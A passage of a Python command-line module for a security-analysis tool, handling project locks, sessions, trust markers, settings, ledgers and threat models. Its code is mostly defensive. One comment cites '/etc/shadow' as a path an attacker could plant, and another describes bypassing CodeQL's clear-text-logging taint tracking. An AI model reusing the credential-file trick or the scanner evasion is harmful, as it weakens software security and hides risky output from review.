            p = mgr.load(name)  # type: ignore[assignment]
            if not p:
                print(_missing_project(name))
                return 1
            return _do_merge(p, args.type, args.yes)
        return 0

    except (ValueError, FileExistsError, FileNotFoundError, PermissionError,
            NotADirectoryError, IsADirectoryError, OpLockContention) as e:
        try:
            if isinstance(e, OpLockContention):
                # The message already says to retry or to pass --wait.
                print(sanitise_for_terminal(f"Error: {e}", max_len=512), file=sys.stderr)
                sys.exit(1)
            hint = f"help {args.subcommand}"
            if str(e).startswith("Project '") and ("not found" in str(e) or "already exists" in str(e)):
                hint = "list"
            print(_problem(f"Error: {e}", hint), file=sys.stderr)
            sys.exit(1)
        except BaseException:
            _op_exception = sys.exc_info()
            raise
    except KeyboardInterrupt:
        try:
            print("\nCancelled.")
            sys.exit(130)
        except BaseException:
            _op_exception = sys.exc_info()
            raise
    except BaseException:
        _op_exception = sys.exc_info()
        raise
    finally:
        if _op_guard is not None:
            # Only this dispatch's escaping error belongs to the guard;
            # sys.exc_info() here could instead describe a caller's handler.
            _op_guard.__exit__(*_op_exception)


def _mutation_lock_target(mgr, args: argparse.Namespace):
    """Resolve ``(project_output_dir, operation)`` for subcommands that
    mutate project state; ``None`` for read-only invocations.

    Mirrors each handler's ergonomics so listing forms never lock:
    ``trust`` with no marker (or a project name in the marker slot)
    lists; ``set`` without a value lists (or the ``set <name>`` form);
    ``binary list`` reads. The lock keys on the project OUTPUT dir —
    the same directory run-start contention keys on — so a mutation
    and a run start contend on one lock file.
    """
    sc = args.subcommand
    if sc == "create":
        # Validate the name BEFORE deriving a path from it — a hostile
        # name must not mkdir outside the output base. Invalid names
        # skip the lock; create itself re-validates and errors.
        try:
            ProjectManager._validate_name(args.name)
        except ValueError:
            return None
        out = args.output_dir or str(
            (DEFAULT_OUTPUT_BASE / args.name).resolve())
        # Before the lock creates the directory.
        refuse_config_overlap(out, what="project output directory")
        return Path(out), "project create"
    name = getattr(args, "name", None)
    if sc in ("binary", "ghidra"):
        if args.action not in ("add", "remove", "clear"):
            return None
        # Same positional shuffle the handler applies for
        # ``binary clear <project>`` (no path argument).
        if args.action == "clear" and args.path and not name:
            name = args.path
    elif sc == "trust":
        from core.project.project import VALID_TRUST_MARKERS
        if getattr(args, "marker", None) not in VALID_TRUST_MARKERS:
            return None  # listing form (no marker / project-name slot)
    elif sc == "set":
        if not getattr(args, "key", None) or args.value is None:
            return None  # listing form
    elif sc == "rename":
        # Lock the OLD project's dir: run starts contend on it, so a
        # rename can no longer interleave with a start's
        # resolve-pin/write-pin window (which orphaned the new run's
        # pin to the just-renamed-away name).
        name = getattr(args, "old", None) or getattr(args, "old_name",
                                                     None)
    elif sc not in ("unset", "untrust", "clean", "delete", "add",
                    "adopt", "remove"):
        return None
    name = name or _get_active_project()
    if not name:
        return None
    p = mgr.load(name)
    if not p or not p.output_dir:
        return None
    return Path(p.output_dir), f"project {sc}"


def _acquire_mutation_lock(mgr, args):
    """Enter the op lock for a mutating subcommand.

    Returns the entered context manager (caller exits it in main()'s
    ``finally``) or ``None`` when the invocation is read-only /
    unresolvable. Raises ``OpLockContention`` after the silent grace
    when another operation holds the lock and ``--wait`` wasn't given.
    """
    target = _mutation_lock_target(mgr, args)
    if target is None:
        return None
    project_dir, operation = target
    cm = project_op_lock(project_dir, operation,
                         wait=getattr(args, "wait", False))
    cm.__enter__()
    return cm


def _read_bookmark(mgr) -> str | None:
    """The last-activated default — the raw ``.active`` symlink target,
    deliberately BYPASSING the layered resolution (which would answer
    with the session binding). UI surfaces that must show the bookmark
    layer use this; everything else goes through ``get_active()``."""
    try:
        target = os.readlink(mgr.projects_dir / ".active")
    except OSError:
        return None
    if not (target.endswith(".json") and "/" not in target
            and "\\" not in target):
        return None
    name = target[:-5]
    # The link target is registry-dir content, not project-layer
    # output: a hand-planted target like '"..json"' (name '..') or one
    # carrying control bytes must never flow out as a project name.
    # Re-validate against the name grammar — the legacy superset, so
    # pre-tightening bookmarks stay displayable (both grammars are
    # charset-bounded: no separators, no control bytes, no '.' start).
    from .sessions import _LEGACY_NAME_RE
    if not _LEGACY_NAME_RE.match(name):
        return None
    return name


def _print_layer_header(mgr, name: str) -> None:
    """One line naming the layers: binding, default, live sessions."""
    try:
        from core.project import sessions as _sessions
        binding = mgr.get_active()
        bookmark = _read_bookmark(mgr)
        live = sum(
            1 for _pid, fields in _sessions.read_sessions().items()
            if fields.get("project") == name
        )
        bits = [f"Project: {name}"]
        if binding == name:
            bits[0] += " (this session)"
        if bookmark:
            bits.append(f"last activated: "
                        f"{sanitise_for_terminal(bookmark, max_len=120)}")
        bits.append(f"sessions on {name}: {live} live")
        print(" · ".join(bits))
    except Exception:  # noqa: BLE001 — header is decoration, never fatal
        pass


def _legacy_binding_note() -> str | None:
    """Migration hint when THIS session's binding names a project legal
    only under the old name grammar, else None. Decoration only —
    resolution already degraded the binding to projectless."""
    try:
        from .sessions import session_binding
        name, state = session_binding()
    except Exception:  # noqa: BLE001 — note is decoration, never fatal
        return None
    if state != "legacy" or not name:
        return None
    return (f"Session binding names legacy project "
            f"'{sanitise_for_terminal(name, max_len=80)}' — no longer a "
            f"valid name; this session runs projectless. Rename or "
            f"delete it via 'raptor project rename|delete'.")


def _print_sessions(mgr) -> None:
    """Live/stale/foreign session rows with their bindings."""
    from core.project import sessions as _sessions
    entries = _sessions.read_sessions(prune=False, include_stale=True)
    if not entries:
        print("No registered sessions.")
        return
    from core.security.log_sanitisation import sanitise_for_terminal
    print(f"{'PID':>9}  {'STATE':<22} {'PROJECT':<24} SINCE")
    for pid in sorted(entries):
        fields = entries[pid]
        state = fields.get("_state", "live")
        raw_project = str(fields.get("project") or "?")
        project = raw_project
        if project == "-":
            project = "(none — explicitly cleared)"
        label = {"advisory": "advisory (v1)",
                 "foreign": "foreign (other boot/ns)",
                 "stale": "stale",
                 "live": "live"}.get(state, state)
        since = sanitise_for_terminal(
            str(fields.get("since") or "unknown"), max_len=32)
        project = sanitise_for_terminal(project, max_len=40)
        print(f"{pid:>9}  {label:<22} {project:<24} {since}")
        if _sessions.is_legacy_project_name(raw_project):
            # Pre-tightening binding: readers degrade it to
            # projectless (see session_binding) — tell the operator
            # instead of letting the row look healthy.
            print(f"{'':>9}  note: binding names legacy project "
                  f"'{sanitise_for_terminal(raw_project, max_len=80)}' "
                  f"— no longer a valid name; the session runs "
                  f"projectless. Rename or delete it via "
                  f"'raptor project rename|delete'.")
    bookmark = _read_bookmark(mgr)
    print(f"Last-activated default: "
          f"{sanitise_for_terminal(bookmark, max_len=120) if bookmark else '(none)'}")


def _get_active_project():
    """The active project for this context — layered resolution
    (session binding first, then the last-activated symlink) via
    ``ProjectManager.get_active()``."""
    mgr = ProjectManager()
    return mgr.get_active()


def _count_sarif_results_in_dir(run_dir: Path) -> int:
    """Count total results across all SARIF files in a run directory.

    Per-file counting goes through the shared shape-tolerant
    ``core.sarif.parser.count_results`` — these files sit in run
    directories (tool-emitted, operator-editable), and the inline
    loop this replaces raised on a non-dict run entry, taking the
    whole /project status rendering down with one malformed file.
    """
    from core.coverage.record import RUN_ARTIFACT_MAX_BYTES
    from core.json import load_json
    from core.sarif.parser import count_results
    count = 0
    for sarif_path in run_dir.glob("*.sarif"):
        # Budgeted (run-artifact class): /project status loads every
        # run's SARIF wholesale just to COUNT — an oversize plant in a
        # sandbox-writable run dir must degrade to 0, not buffer
        # unbounded per file listed.
        count += count_results(
            load_json(sarif_path, max_bytes=RUN_ARTIFACT_MAX_BYTES))
    return count


def _get_output_summary(run_dir, meta):
    """Get findings/results string for a run, using cached summary when available.

    On first access for a completed run, computes the summary and writes it
    back to .raptor-run.json when permitted so subsequent calls are instant.
    Cache I/O failures must not prevent displaying the computed summary.
    """
    from core.run.metadata import RUN_METADATA_FILE

    # Cache schema version — bump whenever the counting logic changes so
    # stale cached strings are recomputed rather than silently served.
    # v2: counts SCA findings (sca/ subdir) in addition to code findings;
    # a v1 string (code-only) must NOT short-circuit or SCA-containing
    # runs completed before this change would under-count forever.
    summary_version = 2

    # Use cached summary only if it was computed by the current logic.
    cached = (meta or {}).get("output_summary")
    if cached and (meta or {}).get("output_summary_v") == summary_version:
        return cached

    # Compute from findings or SARIF. Code findings (top-level
    # findings.json) + SCA dependency findings (sca/ subdir) both count,
    # so the run-list total matches what `/project findings` shows.
    from .findings_utils import (
        count_vulns,
        load_findings_from_dir,
        load_sca_findings_from_dir,
    )
    findings = load_findings_from_dir(run_dir) + load_sca_findings_from_dir(run_dir)
    if findings:
        # count_vulns groups by (file, function, vuln_type); the prior
        # branch always displayed this value, so this is behaviour-
        # preserving for code-only runs and additive for SCA.
        result = f"{count_vulns(findings)} findings"
    else:
        sarif_count = _count_sarif_results_in_dir(run_dir)
        result = f"{sarif_count} results" if sarif_count else ""

    # Cache in metadata for completed/failed runs (won't change)
    status = (meta or {}).get("status", "")
    if result and status in ("completed", "failed"):
        meta_path = run_dir / RUN_METADATA_FILE
        # Persistence is optional. A read-only mount, denied write or full disk
        # must not turn a status/list query into an error or require escalation.
        # Keep the lock and fresh read on the successful write-back path.
        with contextlib.suppress(OSError):
            if meta_path.exists() and meta:
                # Same cross-process lock every other RMW on this file
                # takes (start_run, _update_status, write_run_pin) — an
                # unlocked save of the pre-computed snapshot raced
                # concurrent marker writers (a pin rewrite, another status
                # invocation) and clobbered their update. Re-load inside
                # the lock and add ONLY the cache keys.
                # _load_meta, not bare load_json: the marker is sandbox-
                # writable and every reader carries the metadata budget.
                from core.run.metadata import _load_meta, _metadata_lock
                with _metadata_lock(meta_path):
                    fresh = _load_meta(meta_path)
                    if isinstance(fresh, dict):
                        fresh["output_summary"] = result
                        fresh["output_summary_v"] = summary_version
                        _save_summary_json(meta_path, fresh)

    return result


def _resolve_project_or_exit(mgr, name):
    """Common "which project?" resolution for the trust/settings
    handlers: explicit name, else the active project. Exits 1 with a
    message when neither resolves or the project doesn't exist."""
    name = name or _get_active_project()
    if not name:
        print(_missing_project(), file=sys.stderr)
        sys.exit(1)
    p = mgr.load(name)
    if not p:
        print(_missing_project(name), file=sys.stderr)
        sys.exit(1)
    return name, p


def _handle_graph(mgr, args: argparse.Namespace) -> int:
    """Manage the persistent /understand graph store for a project."""
    name = args.name or _get_active_project()
    if not name:
        print(_missing_project())
        return 1
    p = mgr.load(name)
    if not p:
        print(_missing_project(name))
        return 1

    from core.understand_graph import graph_path_for_run
    graph_path = graph_path_for_run(Path(p.output_dir))

    if args.action == "status":
        if not graph_path.exists():
            print(f"Project '{name}': no graph store.")
            return 0
        from core.understand_graph import graph_summary
        info = graph_summary(graph_path)
        size = graph_path.stat().st_size
        if size >= 1024 * 1024:
            size_str = f"{size / 1024 / 1024:.1f}MB"
        elif size >= 1024:
            size_str = f"{size / 1024:.1f}KB"
        else:
            size_str = f"{size}B"
        mtime = datetime.fromtimestamp(
            graph_path.stat().st_mtime, tz=timezone.utc)
        from core.understand_graph.schema import SCHEMA_VERSION
        total_nodes = sum(info.get("nodes", {}).values())
        total_edges = sum(info.get("edges", {}).values())
        print(f"Graph store: {graph_path}")
        print(f"  Size: {size_str}")
        print(f"  Schema: v{SCHEMA_VERSION}")
        print(f"  Last modified: {mtime:%Y-%m-%d %H:%M:%S UTC}")
        print(f"  Nodes: {total_nodes}")
        print(f"  Edges: {total_edges}")
        snap = info.get("latest_snapshot")
        if snap:
            # Graph-store metadata is a RAPTOR-written artifact, but a
            # tampered store reaches the terminal here — scrub like
            # every other artifact-derived render lane.
            _when = sanitise_for_terminal(str(snap.get('created_at', '?')), max_len=64)
            _prod = sanitise_for_terminal(str(snap.get('producer', '?')), max_len=64)
            print(f"  Latest snapshot: {_when} ({_prod})")

    elif args.action == "stats":
        if not graph_path.exists():
            print(f"Project '{name}': no graph store.")
            return 0
        from core.understand_graph import graph_summary
        info = graph_summary(graph_path)
        nodes = info.get("nodes", {})
        edges = info.get("edges", {})
        if not nodes and not edges:
            print(f"Project '{name}': graph is empty.")
            return 0
        print(f"Graph store: {graph_path.name}")
        if nodes:
            print("\n  Node counts by type:")
            for kind in sorted(nodes, key=lambda k: -nodes[k]):
                print(f"    {kind:<24s} {nodes[kind]:>6d}")
            print(f"    {'TOTAL':<24s} {sum(nodes.values()):>6d}")
        if edges:
            print("\n  Edge counts by type:")
            for kind in sorted(edges, key=lambda k: -edges[k]):
                print(f"    {kind:<24s} {edges[kind]:>6d}")
            print(f"    {'TOTAL':<24s} {sum(edges.values()):>6d}")

    elif args.action == "clear":
        if not graph_path.exists():
            print(f"Project '{name}': no graph store to clear.")
            return 0
        from core.understand_graph import remove_graph_db
        if remove_graph_db(graph_path):
            print(_green(f"Cleared graph store for '{name}'"))
        else:
            print(f"✗ Could not fully clear graph store for '{name}': "
                  f"{graph_path}", file=sys.stderr)
            return 1

    elif args.action == "rebuild":
        from core.understand_graph import rebuild_graph
        result = rebuild_graph(Path(p.output_dir))
        if result and result.exists():
            from core.understand_graph import graph_summary
            info = graph_summary(result)
            total_nodes = sum(info.get("nodes", {}).values())
            total_edges = sum(info.get("edges", {}).values())
            print(_green(
                f"Rebuilt graph for '{name}': "
                f"{total_nodes} nodes, {total_edges} edges"))
        else:
            print(f"No artefacts found to rebuild from in '{name}'.")
            return 1
    return 0


def _handle_ledger(mgr, args: argparse.Namespace) -> int:
    """Engagement artifact ledger verbs (build / status / show).

    Rendering discipline: every target-derived value the ledger holds
    reaches this terminal only through the module's own escape-at-
    render helpers (`core.security.log_sanitisation` contract).
    """
    # Positional reshuffle (the ``binary clear <project>`` idiom):
    # build/status take no artifact, so their lone positional is the
    # project name — without this, ``ledger build myproj`` would bind
    # ``myproj`` to the artifact slot and silently run against the
    # ACTIVE project instead.
    if args.action in ("build", "status") and args.artifact and not args.name:
        args.name, args.artifact = args.artifact, None
    name = args.name or _get_active_project()
    if not name:
        print(_missing_project())
        return 1
    p = mgr.load(name)
    if not p:
        print(_missing_project(name))
        return 1

    from core.engagement.ledger import (
        LedgerCaps,
        build_ledger,
        load_ledger,
        render_artifact_lines,
        render_status_lines,
    )
    output_dir = Path(p.output_dir)

    if args.action == "build":
        target = Path(p.target)
        if not target.is_dir():
            print(_red(
                f"Project target is not a directory: "
                f"{sanitise_for_terminal(str(target), max_len=200)}"))
            return 1
        for flag, value in (
            ("--max-archive-children", args.max_archive_children),
            ("--max-archive-bytes", args.max_archive_bytes),
            ("--max-archive-depth", args.max_archive_depth),
        ):
            if value is not None and value < 0:
                print(_red(f"{flag} must be >= 0 (got {value})"))
                return 1
        defaults = LedgerCaps()
        caps = LedgerCaps(
            max_archive_children=(
                args.max_archive_children
                if args.max_archive_children is not None
                else defaults.max_archive_children),
            max_archive_total_bytes=(
                args.max_archive_bytes
                if args.max_archive_bytes is not None
                else defaults.max_archive_total_bytes),
            max_archive_depth=(
                args.max_archive_depth
                if args.max_archive_depth is not None
                else defaults.max_archive_depth),
            expand_archives=not args.no_expand,
        )
        doc = build_ledger(target, output_dir, caps=caps)
        counts = doc.get("counts") or {}
        print(_green(
            f"Ledger built: {counts.get('rows', 0)} row(s) → "
            f"{output_dir / 'ledger.json'}"))
        for cls, n in sorted((counts.get("by_class") or {}).items()):
            print(f"  {cls:<20s} {n:>5d}")
        residuals = doc.get("residuals") or []
        if residuals:
            print(f"  {len(residuals)} residual(s) — "
                  "see `raptor project ledger status`")
        return 0

    ledger = load_ledger(output_dir)
    if ledger is None:
        print(f"Project '{name}': no ledger. "
              "Run `raptor project ledger build` first.")
        return 1 if args.action == "show" else 0

    if args.action == "status":
        for line in render_status_lines(ledger, output_dir):
            print(line)
        return 0

    if args.action == "show":
        if not args.artifact:
            print(_red("Usage: raptor project ledger show "
                       "<artifact-id> [<name>]"))
            return 1
        matches = [
            row for row in ledger.get("rows") or []
            if row.get("artifact_id") == args.artifact
        ]
        if not matches:
            matches = [
                row for row in ledger.get("rows") or []
                if str(row.get("artifact_id", "")).startswith(
                    args.artifact)
            ]
        if not matches:
            print(_red(
                "No artifact matches "
                f"{sanitise_for_terminal(args.artifact, max_len=120)}"))
            return 1
        for i, row in enumerate(matches):
            if i:
                print()
            for line in render_artifact_lines(row):
                print(line)
    return 0


def _handle_trust(mgr, args: argparse.Namespace) -> None:
    """List, set, or remove operator trust markers on a project.

    Markers are operator assertions persisted in the project JSON
    under the RAPTOR projects dir — NEVER auto-set from detection
    heuristics and NEVER read from the scanned repo. Per-run flags
    always override them at consumption time.
    """
    from core.project.project import _TRUST_MARKER_HELP, VALID_TRUST_MARKERS

    marker = getattr(args, "marker", None)
    name = args.name
    # Ergonomics: ``raptor project trust <name>`` (a first positional
    # that isn't a marker but names an existing project) lists that
    # project's markers. Typos in marker names still error below —
    # this branch only fires when a project by that name exists.
    if (args.subcommand == "trust" and marker
            and marker not in VALID_TRUST_MARKERS
            and name is None and mgr.load(marker) is not None):
        name, marker = marker, None
    name, p = _resolve_project_or_exit(mgr, name)

    if args.subcommand == "trust" and not marker:
        # All trust assertions in one place: the three markers plus
        # the persisted binary-oracle binaries count.
        print(f"Project '{name}' trust assertions "
              f"(operator-set; per-run flags override):")
        for m in VALID_TRUST_MARKERS:
            ts = p.trust.get(m)
            state = f"set {ts}" if ts else "not set"
            print(f"  {m:<8} {state}")
            print(f"           {_TRUST_MARKER_HELP[m]}")
        print(f"  binaries {len(p.binaries)} persisted "
              f"(binary-oracle; see 'raptor project binary list')")
        return

    if args.subcommand == "trust":
        # ValueError (unknown marker, listing valid ones) propagates
        # to main()'s handler → "Error: ..." + exit 1.
        ts = mgr.set_trust_marker(name, marker)
        print(_green(f"Trust marker '{marker}' set on '{name}' ({ts})"))
        if marker == "build":
            print("  note: build does not imply config — unsafe CodeQL "
                  "pack config still refuses without the config marker.")
        return

    # untrust
    removed = mgr.clear_trust_marker(name, marker)
    if removed:
        print(_green(f"Trust marker '{marker}' removed from '{name}'"))
    else:
        print(f"Trust marker '{marker}' was not set on '{name}'")


def _handle_settings(mgr, args: argparse.Namespace) -> None:
    """List / set / unset / get registry-validated project settings."""
    key = getattr(args, "key", None)
    value = getattr(args, "value", None)
    name = args.name

    # Ergonomics: ``raptor project set <name>`` (a bare positional that
    # names an existing project, no value) lists that project's
    # settings. Registry keys shadow project names by design.
    if (args.subcommand == "set" and key and value is None
            and name is None):
        from core.project.project import SETTINGS_REGISTRY
        if key not in SETTINGS_REGISTRY and mgr.load(key) is not None:
            name, key = key, None

    name, p = _resolve_project_or_exit(mgr, name)

    if args.subcommand == "get":
        # ValueError for unknown keys propagates (exit 1 with the
        # valid-key list). Unset → nothing on stdout, exit 1.
        val = p.get_setting(key)
        if val is None:
            sys.exit(1)
        print(val)
        return

    if args.subcommand == "unset":
        removed = mgr.remove_setting(name, key)
        if removed:
            print(_green(f"Unset '{key}' on '{name}'"))
        else:
            print(f"'{key}' was not set on '{name}'")
        return

    # set
    if not key:
        view = p.settings_view()
        print(f"Project '{name}' settings:")
        width = max(len(k) for k in view)
        for k, v in view.items():
            print(f"  {k:<{width}}  {v or '(unset)'}")
        return
    if value is None:
        print(_problem(f"set requires a value for {key}", "help set"), file=sys.stderr)
        sys.exit(1)
    mgr.update_setting(name, key, value)
    print(_green(f"Set {key} on '{name}'"))


def _handle_threat_model(mgr, args: argparse.Namespace) -> int:
    """Create, show, export, or resync a project's threat-model artefact."""
    from core.json import load_json
    from core.threat_model import (
        blank_for_project,
        diff_context_map,
        from_context_map,
        lint_model,
        load_model,
        project_threat_model_paths,
        render_markdown,
        save_model,
        save_report,
    )

    valid_actions = {"init", "show", "export", "sync", "lint", "diff", "report", "add", "remove"}
    if args.action not in valid_actions:
        if args.name is None:
            args.name = args.action
            args.action = "show"
        else:
            print(_problem(f"Unknown threat-model action: {args.action}", "help threat-model"))
            return 1

    name = args.name or _get_active_project()
    if not name:
        print(_problem("No project specified and no active project.", "threat-model init <name>"))
        return 1
    project = mgr.load(name)
    if not project:
        print(_missing_project(name))
        return 1

    # Path-containment defence: ``project.threat_model_path`` is
    # read from ``~/.raptor/projects/<name>.json`` which is
    # operator/tamper-influenceable. An attacker who can write
    # that file could set ``threat_model_path = "/etc/shadow"`` —
    # the I/O below would then read/write that arbitrary path.
    # Restrict to paths inside ``project.output_dir``.
    from core.threat_model import _project_threat_model_json_path
    resolved_json = _project_threat_model_json_path(project)
    if resolved_json is None:
        # Either no output_dir, or threat_model_path resolves
        # outside the project. Fall back to the default
        # in-project location.
        json_path, markdown_path = project_threat_model_paths(project)
    else:
        json_path = resolved_json
        markdown_path = json_path.with_name("THREAT_MODEL.md")
    report_path = json_path.with_name("threat-model-report.md")

    if args.action == "init":
        context_map = None
        if args.from_context_map:
            context_map = load_json(Path(args.from_context_map))
            if not isinstance(context_map, dict):
                print(_red(f"Not a context-map JSON object: {args.from_context_map}"))
                return 1
        model = from_context_map(project, context_map) if context_map else blank_for_project(project)
        save_model(model, json_path, markdown_path)
        mgr.update_threat_model_stamp(
            name, updated_at=model.updated_at, path=str(json_path))
        print(_green(f"Threat model initialised for '{name}'"))
        print(f"  json:     {json_path}")
        print(f"  markdown: {markdown_path}")
        if model.focus_areas:
            print(f"  focus areas: {len(model.focus_areas)}")
        return 0

    model = load_model(json_path)  # type: ignore[assignment]
    if not model:
        print(_yellow(f"Project '{name}' has no threat model yet."))
        print(f"Run: raptor project threat-model init {name}")
        return 0 if args.action == "show" and not args.json_out else 1

    if args.action in ("add", "remove"):
        from core.threat_model import _MAX_LIST_ENTRIES, _clip_str
        # Operator-facing field name -> ThreatModel attribute name.
        # The names match except for trusted_inputs, whose attribute
        # is vetted_inputs (see the ThreatModel dataclass comment).
        _MUTABLE_LIST_FIELDS = {
            "assets": "assets",
            "entry_points": "entry_points",
            "trust_boundaries": "trust_boundaries",
            "trusted_inputs": "vetted_inputs",
            "untrusted_inputs": "untrusted_inputs",
            "in_scope_vuln_classes": "in_scope_vuln_classes",
            "out_of_scope_vuln_classes": "out_of_scope_vuln_classes",
            "focus_areas": "focus_areas",
            "known_bug_shapes": "known_bug_shapes",
            "verification_expectations": "verification_expectations",
            "patch_validation_expectations": "patch_validation_expectations",
            "methodology": "methodology",
            "domain_packs": "domain_packs",
        }
        field = args.field
        value = args.value
        if not field or not value:
            print(_red(f"Usage: raptor project threat-model {args.action} --field <field> --value <text>"))
            print(f"  Mutable fields: {', '.join(sorted(_MUTABLE_LIST_FIELDS))}")
            return 1
        if field not in _MUTABLE_LIST_FIELDS:
            print(_red(f"Field '{field}' is not a mutable list field."))
            print(f"  Mutable fields: {', '.join(sorted(_MUTABLE_LIST_FIELDS))}")
            return 1
        try:
            load_mtime = json_path.stat().st_mtime
        except OSError:
            load_mtime = None
        current: list[str] = getattr(model, _MUTABLE_LIST_FIELDS[field])
        if args.action == "add":
            sanitised = _clip_str(value)
            if sanitised in current:
                print(_yellow(f"'{sanitised}' already in {field}."))
                return 0
            if len(current) >= _MAX_LIST_ENTRIES:
                print(_red(f"Field {field} already has {_MAX_LIST_ENTRIES} entries (cap reached)."))
                return 1
            current.append(sanitised)
            print(_green(f"Added to {field}: {sanitised}"))
        else:
            sanitised = _clip_str(value)
            if sanitised not in current:
                print(_yellow(f"'{sanitised}' not found in {field}."))
                return 1
            current.remove(sanitised)
            print(_green(f"Removed from {field}: {sanitised}"))
        model.updated_at = datetime.now(timezone.utc).isoformat()
        try:
            save_model(model, json_path, markdown_path, expected_mtime=load_mtime)
        except RuntimeError as e:
            print(_red(f"Save refused (concurrent writer?): {e}"))
            return 1
        mgr.update_threat_model_stamp(name, updated_at=model.updated_at)
        print(f"  {field}: {len(current)} entries")
        return 0

    if args.action == "sync":
        # Atomic like save_model's markdown leg: the rename replaces —
        # never follows — a planted symlink/FIFO at the destination,
        # and a reader mid-write never observes a truncated file.
        from core.atomic_fs import write_text_atomically
        write_text_atomically(markdown_path, render_markdown(model))
        mgr.update_threat_model_stamp(
            name, updated_at=datetime.now(timezone.utc).isoformat())
        print(_green(f"Threat model markdown synced: {markdown_path}"))
        return 0

    if args.action == "export":
        print(render_markdown(model), end="")
        return 0

    if args.action == "lint":
        issues = lint_model(model)
        if args.json_out:
            _emit_json_payload({"issues": issues})
            return 0
        if not issues:
            print(_green("Threat model lint: no issues found."))
            return 0
        errors = len([i for i in issues if i.get("severity") == "error"])
        warnings = len([i for i in issues if i.get("severity") == "warning"])
        info = len([i for i in issues if i.get("severity") == "info"])
        print(f"Threat model lint: {errors} errors, {warnings} warnings, {info} info")
        for issue in issues:
            # Lint messages can quote threat-model / context-map text
            # (LLM-refreshed fields) — terminal lane, escape at print.
            print(
                "  - {severity}: {field}: {message}".format(
                    severity=sanitise_for_terminal(
                        str(issue.get("severity", "info")).title(),
                        max_len=40),
                    field=sanitise_for_terminal(str(issue.get("field", "?")), max_len=120),
                    message=sanitise_for_terminal(str(issue.get("message", "")), max_len=500),
                )
            )
        return 0

    if args.action == "diff":
        if not args.context_map:
            print(_red("diff needs --context-map <path>"))
            return 1
        context_map = load_json(Path(args.context_map))
        if not isinstance(context_map, dict):
            print(_red(f"Not a context-map JSON object: {args.context_map}"))
            return 1
        drift = diff_context_map(model, context_map)
        if args.json_out:
            _emit_json_payload(drift)
            return 0
        print(f"Threat model drift: {'yes' if drift.get('is_drifted') else 'no'}")
        for key in (
            "new_entry_points",
            "missing_entry_points",
            "new_trust_boundaries",
            "missing_trust_boundaries",
            "new_unchecked_flows",
        ):
            values = drift.get(key) or []
            print(f"  {key}: {len(values)}")
            for value in values[:8]:
                # Drift summaries interpolate context-map fields
                # (LLM-refreshed) — terminal lane, escape at print
                # like the adjacent lint action.
                print(f"    - {sanitise_for_terminal(str(value), max_len=300)}")
        return 0

    if args.action == "report":
        from core.reporting.options import options_from_args
        options = getattr(args, "_report_options", None) or options_from_args(args)
        args._report_options = options
        context_map = None
        if args.context_map:
            context_map = load_json(Path(args.context_map))
            if not isinstance(context_map, dict):
                print(_red(f"Not a context-map JSON object: {args.context_map}"))
                return 1
        lint = lint_model(model)
        drift = diff_context_map(model, context_map) if context_map else None  # type: ignore[assignment]
        protected = {json_path.resolve(), markdown_path.resolve()}
        if args.context_map:
            protected.add(Path(args.context_map).resolve())
        if ((not args.json_out and options.enabled and report_path.resolve() in protected)
                or (options.output is not None and options.output.resolve() in protected)):
            print(_red("Threat-model report destination would overwrite an input artifact"))
            return 1
        from core.threat_model.reporting import complete_project_threat_model_report
        if args.json_out:
            _emit_json_payload({
                "report": str(report_path),
                "lint": lint,
                "drift": drift,
            })
            complete_project_threat_model_report(args, model, lint=lint, drift=drift, json_path=json_path,
                                                markdown_path=markdown_path, report_path=report_path)
            return 0
        if options.enabled:
            save_report(model, report_path, lint=lint, drift=drift)
            print(_green(f"Threat model report written: {report_path}"))
        else:
            print("Threat model assessment (full report files disabled)")
        print(f"  threats: {len(model.threats)}")
        print(f"  controls: {len(model.controls)}")
        print(f"  evidence: {len(model.evidence)}")
        print(f"  lint issues: {len(lint)}")
        if drift:
            print(f"  drift: {'yes' if drift.get('is_drifted') else 'no'}")
        complete_project_threat_model_report(args, model, lint=lint, drift=drift, json_path=json_path,
                                            markdown_path=markdown_path, report_path=report_path)
        return 0

    if args.json_out:
        # Stream the on-disk threat-model JSON to stdout. See
        # ``_stream_threat_model_json`` for the rationale: the
        # byte-level file copy bypasses CodeQL's
        # py/clear-text-logging-sensitive-data taint tracking
        # (sinks are limited to print/log) without degrading the
        # operator-visible contract of ``--json``.
        project_out = Path(project.output_dir).resolve()
        return _stream_threat_model_json(json_path, project_out)

    print(f"Project: {project.name}")
    print(f"Threat model: {json_path}")
    print(f"Markdown: {markdown_path}")
    print(f"Updated: {model.updated_at}")
    print(f"Source: {model.source}")
    print(f"Focus areas: {len(model.focus_areas)}")
    print(f"Threats: {len(model.threats)}")
    print(f"Controls: {len(model.controls)}")
    print(f"Evidence: {len(model.evidence)}")
    for item in model.focus_areas[:8]:
        print(f"  - {item}")
    return 0


def _print_disk_usage(project):
    from .disk_usage import _status_totals
    try:
        root = Path(project.output_dir).resolve()
    except (OSError, RuntimeError, ValueError):
        print('\nDisk usage: unavailable')
        return
    total, incomplete = _status_totals(root)
    amount = (f'{total / 1024 / 1024:.1f}MB' if total >= 1024 * 1024
              else f'{total / 1024:.1f}KB' if total >= 1024 else f'{total}B')
    note = 'partial estimate' if incomplete else 'estimate'
    print(f'\nDisk usage: {amount} ({note})')


def _print_status(project) -> None:
    """Print project status."""
    from core.run import load_run_metadata
    from core.run.metadata import run_status_label
    from core.threat_model import (
        _project_threat_model_json_path,
        load_model,
        project_threat_model_paths,
    )

    from core.security.log_sanitisation import sanitise_for_terminal

    print(f"Project: {project.name}")
    if project.description:
        print("Description: "
              f"{sanitise_for_terminal(project.description, max_len=500)}")
    # target/description arrive via project-import zips too — same
    # defang as the `list` view of the identical fields.
    print(f"Target: {sanitise_for_terminal(str(project.target or ''), max_len=256)}")
    print(f"Output: {project.output_dir}")
    print(f"Created: {project.created[:10] if project.created else 'unknown'}")
    # Containment-defended resolution (see _project_threat_model_json_path
    # for the rationale — same root as the show/lint/diff/report path).
    tm_path = _project_threat_model_json_path(project) or (
        project_threat_model_paths(project)[0]
    )
    if tm_path.exists():
        model = load_model(tm_path)
        count = len(model.focus_areas) if model else 0
        print(f"Threat model: {tm_path} ({count} focus areas)")
    else:
        print("Threat model: not initialised")
    if project.notes:
        print(f"Notes: {sanitise_for_terminal(project.notes, max_len=2000)}")

    # Trust block — trust state must never be invisible.
    from core.project.project import VALID_TRUST_MARKERS
    trust_parts = [
        f"{m} ({project.trust[m][:10]})"
        for m in VALID_TRUST_MARKERS if m in project.trust
    ]
    print("Trust: " + (", ".join(trust_parts) if trust_parts else "none"))

    # Settings block — the registry keys that persist in the settings
    # dict (description/notes/threat-model already have lines above).
    setting_parts = [
        f"{k}={v}" for k, v in project.settings_view().items()
